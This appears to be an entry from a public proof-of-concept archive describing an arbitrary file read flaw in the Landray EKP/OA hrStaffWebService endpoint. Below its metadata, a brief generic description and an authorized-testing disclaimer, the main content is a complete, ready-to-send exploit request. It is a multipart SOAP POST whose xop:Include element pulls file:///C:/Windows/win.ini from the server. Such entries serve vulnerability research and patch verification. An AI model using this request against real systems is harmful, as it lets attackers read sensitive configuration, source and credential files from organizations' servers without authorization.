---
title: 蓝凌OA hrstaffwebservice 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: landray
product: 蓝凌EKP
published: '2024-10-30'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/2b700a30-c325-4be6-959b-feb7aee3ebae
biupoc_url: https://poc.biu.life/ti/tjAc6ckm9Pn0-n6myv8nfvseE-ir5UQp7VFnXasRkSZFHckbT-iNVc_zKG6kinESX3y3ov-RNCDsPXaHc4d0SXsVqIssJ7nvLNpnc1zr
references: []
---

# 蓝凌OA hrstaffwebservice 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tjAc6ckm9Pn0-n6myv8nfvseE-ir5UQp7VFnXasRkSZFHckbT-iNVc_zKG6kinESX3y3ov-RNCDsPXaHc4d0SXsVqIssJ7nvLNpnc1zr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：蓝凌EKP
- **收录日期**：2024-10-30
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
POST /sys/webservice/hrStaffWebService HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.3319.102 Safari/537.36
Connection: close
Content-Type: multipart/related; boundary=----4upt9dwdca8rtwq9osuz
SOAPAction: ""
Accept-Encoding: gzip, deflate
 
------4upt9dwdca8rtwq9osuz
Content-Disposition: form-data; name="a"
 
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.staff.hr.kmss.landray.com/">
<soapenv:Header/>
<soapenv:Body>
    <web:getHrStaffElements>
        <arg0>
            <beginTimeStamp>a</beginTimeStamp>
            <count><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///C:/Windows/win.ini"/></count>
        </arg0>
    </web:getHrStaffElements>
</soapenv:Body>
</soapenv:Envelope>
------4upt9dwdca8rtwq9osuz--
```

独立文件：[`pocs/2024/2024_蓝凌oa-hrstaffwebservice-任意文件读取漏洞.http`](../../pocs/2024/2024_蓝凌oa-hrstaffwebservice-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/2b700a30-c325-4be6-959b-feb7aee3ebae
- 无
